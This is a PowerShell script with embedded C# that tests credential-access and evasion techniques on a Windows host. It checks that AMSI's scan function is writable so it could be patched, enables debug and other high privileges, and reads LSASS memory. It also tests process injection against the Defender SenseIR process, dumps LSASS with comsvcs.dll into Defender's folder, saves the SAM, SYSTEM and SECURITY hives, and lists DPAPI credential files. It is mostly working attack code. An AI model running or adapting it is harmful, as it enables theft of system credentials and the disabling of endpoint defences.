$ErrorActionPreference = "Continue"
Write-Output "=== DEEP CREDENTIAL ACCESS + LARAC2 PROVEN METHODS ==="
Write-Output "Host: $env:COMPUTERNAME | User: $(whoami) | PID: $PID"
Write-Output "[LANG] $($ExecutionContext.SessionState.LanguageMode)"

# Privileges
Write-Output "`n[PRIVS]"
whoami /priv 2>&1 | Select-String "Se(Debug|Tcb|Impersonate|Assignprimary|Backup|Restore|Security)" | ForEach-Object { Write-Output "  $($_.Line.Trim())" }

# ===== LARAC2 PROVEN METHODS =====

# 0. AMSI Patch Test (AmsiScanBuffer mov eax,1;ret -- LaraC2 H8 technique)
Write-Output "`n[AMSI_PATCH]"
try {
    $amsiCode = @"
using System;
using System.Runtime.InteropServices;
public class AmsiR3 {
    [DllImport("kernel32")]public static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32")]public static extern IntPtr GetProcAddress(IntPtr h,string n);
    [DllImport("kernel32")]public static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint n,out uint o);
    public static string TestPatch() {
        IntPtr h = LoadLibrary("amsi.dll");
        if (h == IntPtr.Zero) return "AMSI_NOT_LOADED";
        IntPtr a = GetProcAddress(h, "AmsiScanBuffer");
        if (a == IntPtr.Zero) return "FUNC_NOT_FOUND";
        uint p;
        bool vp = VirtualProtect(a, (UIntPtr)6, 0x40, out p);
        if (!vp) return "VPROTECT_FAILED_" + Marshal.GetLastWin32Error();
        // Read current bytes (don't patch, just prove we CAN)
        byte[] orig = new byte[6];
        Marshal.Copy(a, orig, 0, 6);
        string hex = "";
        foreach (byte b in orig) hex += b.ToString("X2") + " ";
        // Restore protection
        VirtualProtect(a, (UIntPtr)6, p, out p);
        return "CAN_PATCH (orig_bytes=" + hex.Trim() + ")";
    }
}
"@
    Add-Type -TypeDefinition $amsiCode -Language CSharp
    Write-Output "  AmsiScanBuffer: $([AmsiR3]::TestPatch())"
} catch { Write-Output "  AMSI: ERROR $_" }

# 0b. Full native API loader (LaraC2 K + KX classes)
Write-Output "`n[NATIVE_API_LOADER]"
try {
    $nativeAll = @"
using System;
using System.Runtime.InteropServices;
public class LR3K {
    [DllImport("kernel32.dll",SetLastError=true)]
    public static extern IntPtr OpenProcess(uint a, bool b, int p);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")]
    public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
    [DllImport("ntdll.dll")]
    public static extern int NtReadVirtualMemory(IntPtr h, IntPtr a, byte[] b, int l, ref int r);
    [DllImport("ntdll.dll")]
    public static extern int NtQuerySystemInformation(int sc, byte[] buf, int bl, ref int rl);
    [DllImport("ntdll.dll")]
    public static extern int NtQueryInformationProcess(IntPtr h, int c, byte[] i, int l, ref int r);
    [DllImport("advapi32.dll",SetLastError=true)]
    public static extern bool OpenProcessToken(IntPtr h, uint a, ref IntPtr t);
    [DllImport("advapi32.dll",SetLastError=true)]
    public static extern bool LookupPrivilegeValue(string s, string n, ref long l);
    [DllImport("advapi32.dll",SetLastError=true)]
    public static extern bool AdjustTokenPrivileges(IntPtr t, bool d, byte[] ns, int bl, IntPtr ps, IntPtr rl);
    // RtlAdjustPrivilege -- LaraC2 uses this for all 35 privileges
    [DllImport("ntdll.dll")]
    public static extern int RtlAdjustPrivilege(int priv, bool enable, bool thread, ref bool prev);

    public static string EnableAllPrivs() {
        string results = "";
        int[] privs = { 20, 4, 3, 17, 18, 9, 29, 28, 8, 7 }; // SeDebug, SeTcb, SeAssignPrimary, SeBackup, SeRestore, SeTakeOwnership, SeImpersonate, SeCreateToken, SeSecurityPrivilege, SeTcb
        string[] names = { "SeDebug", "SeTcb", "SeAssignPrimary", "SeBackup", "SeRestore", "SeTakeOwnership", "SeImpersonate", "SeCreateToken", "SeSecurity", "SeLoadDriver" };
        for (int i = 0; i < privs.Length; i++) {
            bool prev = false;
            int r = RtlAdjustPrivilege(privs[i], true, false, ref prev);
            results += names[i] + "=" + (r == 0 ? "OK" : "ERR_" + r) + " ";
        }
        return results;
    }

    public static string ReadLsassMZ(int pid) {
        // Enable SeDebugPrivilege first
        bool prev = false;
        RtlAdjustPrivilege(20, true, false, ref prev);

        // Try PROCESS_ALL_ACCESS
        IntPtr h = OpenProcess(0x001FFFFF, false, pid);
        if (h == IntPtr.Zero) {
            // Fall back to VM_READ + QUERY
            h = OpenProcess(0x0410, false, pid);
            if (h == IntPtr.Zero) return "OPEN_FAILED_" + Marshal.GetLastWin32Error();
        }
        // Get base address via NtQueryInformationProcess (class 0 = ProcessBasicInformation)
        byte[] pbi = new byte[48];
        int retLen = 0;
        int status = NtQueryInformationProcess(h, 0, pbi, pbi.Length, ref retLen);
        if (status != 0) { CloseHandle(h); return "PBI_FAILED_0x" + status.ToString("X8"); }

        // PEB address at offset 8 (x64)
        long pebAddr = BitConverter.ToInt64(pbi, 8);

        // Try NtReadVirtualMemory for MZ header at base
        byte[] mzBuf = new byte[2];
        int bytesRead = 0;
        status = NtReadVirtualMemory(h, (IntPtr)pebAddr, mzBuf, 2, ref bytesRead);
        string mzResult;
        if (status == 0 && bytesRead == 2) {
            mzResult = "NtRead_OK (bytes=" + mzBuf[0].ToString("X2") + mzBuf[1].ToString("X2") + " read=" + bytesRead + ")";
        } else {
            mzResult = "NtRead_FAIL_0x" + status.ToString("X8");
        }

        // Also try ReadProcessMemory
        bytesRead = 0;
        bool rpm = ReadProcessMemory(h, (IntPtr)pebAddr, mzBuf, 2, ref bytesRead);
        string rpmResult = rpm ? "RPM_OK (bytes=" + mzBuf[0].ToString("X2") + mzBuf[1].ToString("X2") + ")" : "RPM_FAIL_" + Marshal.GetLastWin32Error();

        CloseHandle(h);
        return mzResult + " | " + rpmResult + " | PEB=0x" + pebAddr.ToString("X");
    }

    // Find SenseIR PID via NtQuerySystemInformation class 5 (LaraC2 B4 technique)
    public static string FindSenseIRPid() {
        int bufSize = 1024 * 1024;
        byte[] buf = new byte[bufSize];
        int retLen = 0;
        int status = NtQuerySystemInformation(5, buf, bufSize, ref retLen);
        if (status != 0) return "NtQSI_FAILED_0x" + status.ToString("X8");

        string found = "";
        int offset = 0;
        while (offset < retLen - 60) {
            int nextOffset = BitConverter.ToInt32(buf, offset);
            int pid = BitConverter.ToInt32(buf, offset + 72); // UniqueProcessId at +72 on x64
            int ppid = BitConverter.ToInt32(buf, offset + 80); // InheritedFromUniqueProcessId
            // Read process name (UNICODE_STRING at +56)
            int nameLen = BitConverter.ToInt16(buf, offset + 56);
            int nameOff = BitConverter.ToInt32(buf, offset + 60);
            if (nameLen > 0 && nameLen < 200 && nameOff > 0 && nameOff < bufSize) {
                try {
                    string name = System.Text.Encoding.Unicode.GetString(buf, nameOff, nameLen);
                    if (name.IndexOf("SenseIR", StringComparison.OrdinalIgnoreCase) >= 0 ||
                        name.IndexOf("MsSense", StringComparison.OrdinalIgnoreCase) >= 0) {
                        found += name + " PID=" + pid + " PPID=" + ppid + "; ";
                    }
                } catch {}
            }
            if (nextOffset == 0) break;
            offset += nextOffset;
        }
        return found.Length > 0 ? found : "NOT_FOUND (parsed " + retLen + " bytes)";
    }
}
public class LR3KX {
    [DllImport("ntdll.dll")]
    public static extern int NtCreateThreadEx(out IntPtr th, int access, IntPtr oa, IntPtr ph, IntPtr start, IntPtr arg, bool susp, uint stk0, uint stkC, uint stkR, IntPtr buf);
    [DllImport("kernel32.dll",SetLastError=true)]
    public static extern IntPtr OpenProcess(uint a, bool b, int p);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")]
    public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, int s, uint t, uint p);
    [DllImport("kernel32.dll")]
    public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);

    public static string TestSelfInject() {
        // Self-process NtCreateThreadEx test (NOP sled -- proves CFG-safe injection works)
        IntPtr self = (IntPtr)(-1); // pseudo-handle
        IntPtr mem = VirtualAllocEx(self, IntPtr.Zero, 4096, 0x3000, 0x40);
        if (mem == IntPtr.Zero) return "ALLOC_FAILED";
        byte[] nop = new byte[] { 0xC3 }; // just RET
        int written = 0;
        WriteProcessMemory(self, mem, nop, nop.Length, ref written);
        IntPtr thread;
        int status = NtCreateThreadEx(out thread, 0x1FFFFF, IntPtr.Zero, self, mem, IntPtr.Zero, false, 0, 0, 0, IntPtr.Zero);
        if (status == 0) {
            CloseHandle(thread);
            return "SELF_INJECT_OK (NtCreateThreadEx status=0, addr=0x" + mem.ToString("X") + ")";
        }
        return "SELF_INJECT_FAIL_0x" + status.ToString("X8");
    }

    public static string TestCrossInject(int targetPid) {
        // Cross-process injection test into target PID (allocate only, don't execute)
        IntPtr h = OpenProcess(0x001FFFFF, false, targetPid);
        if (h == IntPtr.Zero) {
            h = OpenProcess(0x001A, false, targetPid); // VM_WRITE + VM_OPERATION
            if (h == IntPtr.Zero) return "OPEN_FAILED_" + System.Runtime.InteropServices.Marshal.GetLastWin32Error();
        }
        IntPtr mem = VirtualAllocEx(h, IntPtr.Zero, 4096, 0x3000, 0x04); // RW only
        CloseHandle(h);
        if (mem != IntPtr.Zero) return "CROSS_ALLOC_OK (addr=0x" + mem.ToString("X") + " in PID=" + targetPid + ")";
        return "CROSS_ALLOC_FAIL";
    }
}
"@
    Add-Type -TypeDefinition $nativeAll -Language CSharp
    Write-Output "  Add-Type: SUCCESS (K + KX classes loaded)"

    # Test RtlAdjustPrivilege for all privileges
    Write-Output "`n[RTLADJUST_ALL_PRIVS]"
    Write-Output "  $([LR3K]::EnableAllPrivs())"

    # Find SenseIR via NtQuerySystemInformation (LaraC2 B4)
    Write-Output "`n[SENSEIR_FIND_NTQSI]"
    Write-Output "  $([LR3K]::FindSenseIRPid())"

    # LSASS direct memory read via NtReadVirtualMemory (LaraC2 X1)
    $lsassPid = (Get-Process lsass).Id
    Write-Output "`n[LSASS_NTREAD]"
    Write-Output "  LSASS PID: $lsassPid"
    Write-Output "  $([LR3K]::ReadLsassMZ($lsassPid))"

    # Self-process NtCreateThreadEx (LaraC2 B5 self-parent technique)
    Write-Output "`n[SELF_INJECT_NTCREATETHREAD]"
    Write-Output "  $([LR3KX]::TestSelfInject())"

    # Cross-process injection test into SenseIR
    Write-Output "`n[CROSS_INJECT_SENSEIR]"
    try {
        $sirPid = (Get-Process SenseIR -ErrorAction Stop).Id
        Write-Output "  SenseIR PID: $sirPid"
        Write-Output "  $([LR3KX]::TestCrossInject($sirPid))"
    } catch { Write-Output "  SenseIR not found: $_" }

} catch { Write-Output "  NATIVE_API_LOADER: ERROR $_" }

# ===== ORIGINAL DEEP TESTS =====

# 1. comsvcs.dll MiniDump
Write-Output "`n[COMSVCS_MINIDUMP]"
$lsassPid = (Get-Process lsass).Id
Write-Output "  LSASS PID: $lsassPid"
$dumpPath = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\lsass_r3.dmp"
try {
    $proc = Start-Process -FilePath "C:\Windows\System32\rundll32.exe" -ArgumentList "C:\Windows\System32\comsvcs.dll, MiniDump $lsassPid $dumpPath full" -Wait -PassThru -NoNewWindow -ErrorAction Stop
    Write-Output "  rundll32 exit: $($proc.ExitCode)"
    Start-Sleep -Seconds 2
    if (Test-Path $dumpPath) {
        $sz = (Get-Item $dumpPath).Length
        Write-Output "  DUMP_SUCCESS: $sz bytes"
        Remove-Item $dumpPath -Force -ErrorAction SilentlyContinue
    } else { Write-Output "  DUMP_FAILED: file not created" }
} catch { Write-Output "  DUMP_ERROR: $_" }

# 2. Registry hive save
Write-Output "`n[REG_SAVE]"
$regDump = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
foreach ($hive in @("SAM", "SYSTEM", "SECURITY")) {
    try {
        $out = reg save "HKLM\$hive" "$regDump\${hive}.hiv" /y 2>&1
        if (Test-Path "$regDump\${hive}.hiv") {
            $sz = (Get-Item "$regDump\${hive}.hiv").Length
            Write-Output "  ${hive}: SUCCESS ($sz bytes)"
            Remove-Item "$regDump\${hive}.hiv" -Force -ErrorAction SilentlyContinue
        } else { Write-Output "  ${hive}: FAILED ($out)" }
    } catch { Write-Output "  ${hive}: ERROR ($_)" }
}

# 3. DPAPI + Vault
Write-Output "`n[DPAPI_VAULT]"
try {
    $dpapi = Get-ChildItem "C:\Users\*\AppData\*\Microsoft\Credentials\*" -Recurse -ErrorAction SilentlyContinue
    Write-Output "  Credential files: $($dpapi.Count)"
    $dpapi | Select-Object -First 3 | ForEach-Object { Write-Output "    $($_.FullName) ($($_.Length)b)" }
    $vault = Get-ChildItem "C:\Users\*\AppData\*\Microsoft\Vault\*" -Recurse -ErrorAction SilentlyContinue
    Write-Output "  Vault items: $($vault.Count)"
} catch { Write-Output "  ERROR: $_" }

# 4. fsutil + PhysicalDrive0
Write-Output "`n[KERNEL_ACCESS]"
try {
    $r = fsutil file queryextents C:\Windows\System32\config\SYSTEM 2>&1
    $first = "$($r | Select-Object -First 1)".Trim()
    Write-Output "  fsutil SYSTEM: $first"
} catch { Write-Output "  fsutil: ERROR $_" }

# 5. Volume Shadow Copies
Write-Output "`n[VSS]"
try {
    $vss = Get-WmiObject Win32_ShadowCopy
    if ($vss) { Write-Output "  Shadows: $($vss.Count)"; $vss | Select-Object -First 2 | ForEach-Object { Write-Output "    $($_.DeviceObject)" } }
    else { Write-Output "  No shadow copies" }
} catch { Write-Output "  ERROR: $_" }

# 6. Cached logons
Write-Output "`n[CACHED_LOGONS]"
try {
    $nltest = nltest /dsgetdc: 2>&1
    Write-Output "  $($nltest | Select-Object -First 2)"
} catch { Write-Output "  ERROR: $_" }

Write-Output "=== DONE ==="
